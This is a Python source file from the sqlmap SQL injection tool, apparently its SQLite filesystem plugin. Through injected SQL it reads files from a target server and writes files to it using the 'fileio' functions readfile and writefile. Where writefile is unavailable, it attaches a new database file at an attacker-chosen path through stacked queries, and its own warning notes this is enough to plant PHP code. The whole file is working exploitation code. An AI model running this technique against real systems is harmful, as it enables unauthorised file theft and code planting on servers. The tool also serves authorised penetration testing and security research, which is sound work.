#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

from lib.core.common import randomStr
from lib.core.common import singleTimeWarnMessage
from lib.core.convert import encodeHex
from lib.core.data import conf
from lib.core.data import kb
from lib.core.data import logger
from lib.core.decorators import cachedmethod
from lib.core.enums import CHARSET_TYPE
from lib.core.enums import EXPECTED
from lib.core.enums import PLACE
from lib.core.exception import SqlmapUnsupportedFeatureException
from lib.request import inject
from plugins.generic.filesystem import Filesystem as GenericFilesystem

class Filesystem(GenericFilesystem):
    @cachedmethod
    def _checkFunction(self, name):
        """
        Checks for the presence of a specific SQL function inside the back-end
        DBMS (e.g. 'readfile'/'writefile' from the non-core 'fileio' extension,
        as the sqlite3 command line client has those built in, while the host
        application usually doesn't)
        """

        return inject.checkBooleanExpression("(SELECT COUNT(*) FROM pragma_function_list WHERE name='%s')>0" % name)

    def nonStackedReadFile(self, remoteFile):
        if not self._checkFunction("readfile"):
            errMsg = "on SQLite it is not possible to read files without "
            errMsg += "the 'fileio' extension function 'readfile' being "
            errMsg += "available inside the back-end DBMS"
            raise SqlmapUnsupportedFeatureException(errMsg)

        if not kb.bruteMode:
            infoMsg = "fetching file: '%s'" % remoteFile
            logger.info(infoMsg)

        return inject.getValue("HEX(readfile('%s'))" % remoteFile, charsetType=CHARSET_TYPE.HEXADECIMAL)

    def stackedReadFile(self, remoteFile):
        return self.nonStackedReadFile(remoteFile)

    def nonStackedWriteFile(self, localFile, remoteFile, fileType, forceCheck=False):
        if not self._checkFunction("writefile"):
            errMsg = "on SQLite it is not possible to write files without "
            errMsg += "the 'fileio' extension function 'writefile' being "
            errMsg += "available inside the back-end DBMS"
            raise SqlmapUnsupportedFeatureException(errMsg)

        logger.debug("encoding file to its hexadecimal string value")

        fcEncodedList = self.fileEncode(localFile, "hex", True)
        fcEncodedStr = fcEncodedList[0][2:]
        fcEncodedStrLen = len(fcEncodedStr)

        if kb.injection.place == PLACE.GET and fcEncodedStrLen > 8000:
            warnMsg = "as the injection is on a GET parameter and the file "
            warnMsg += "to be written is %d bytes long (hex-encoded), " % fcEncodedStrLen
            warnMsg += "this might cause errors in the file "
            warnMsg += "writing process"
            logger.warning(warnMsg)

        debugMsg = "exporting the %s file content to file '%s'" % (fileType, remoteFile)
        logger.debug(debugMsg)

        # Note: 'unhex' (SQLite >= 3.41.0) keeps the write binary-safe; the hex
        # string survives sqlmap's string escaping (it becomes CHAR(...) of the
        # ASCII hex digits, which 'unhex' decodes back to the original bytes)
        if self._checkFunction("unhex"):
            content = "unhex('%s')" % fcEncodedStr
        else:
            warnMsg = "the back-end DBMS does not have the 'unhex' function "
            warnMsg += "(SQLite >= 3.41.0); the file will be written from a "
            warnMsg += "textual value and non-ASCII bytes may get corrupted"
            singleTimeWarnMessage(warnMsg)

            with open(localFile, "rb") as f:
                content = "'%s'" % f.read().decode("latin-1").replace("'", "''")

        inject.getValue("writefile('%s',%s)" % (remoteFile, content), expected=EXPECTED.INT, charsetType=CHARSET_TYPE.DIGITS)

        return self.askCheckWrittenFile(localFile, remoteFile, forceCheck)

    def stackedWriteFile(self, localFile, remoteFile, fileType, forceCheck=False):
        if self._checkFunction("writefile"):
            return self.nonStackedWriteFile(localFile, remoteFile, fileType, forceCheck)

        with open(localFile, "rb") as f:
            content = f.read()

        # NOTE: content has to fit into one page as otherwise SQLite splits it
        pageSize = 4096
        while pageSize < len(content) + 256:
            pageSize *= 2

        if pageSize > 65536:
            errMsg = "on SQLite it is not possible to write files larger than 65280 bytes "
            errMsg += "without the 'fileio' extension function 'writefile'"
            raise SqlmapUnsupportedFeatureException(errMsg)

        warnMsg = "function 'writefile' is not available. Going to write a new SQLite "
        warnMsg += "database file having the content of the local file inside, which is "
        warnMsg += "enough for (e.g.) PHP code as everything around it is ignored"
        logger.warning(warnMsg)

        db, table = randomStr(lowercase=True), randomStr(lowercase=True)

        statements = (
            "ATTACH DATABASE '%s' AS %s" % (remoteFile, db),
            "PRAGMA %s.page_size=%d" % (db, pageSize),
            "CREATE TABLE %s.%s(%s BLOB)" % (db, table, self.tblField),
            "INSERT INTO %s.%s VALUES(X'%s')" % (db, table, encodeHex(content, binary=False)),
            "DETACH DATABASE %s" % db
        )

        # NOTE: everything has to be in one request, as ATTACH lasts only as long as the connection
        for query in (statements if conf.direct else (';'.join(statements),)):
            inject.goStacked(query)

        infoMsg = "the file '%s' should be written now, although that cannot be confirmed" % remoteFile
        logger.info(infoMsg)

        return True
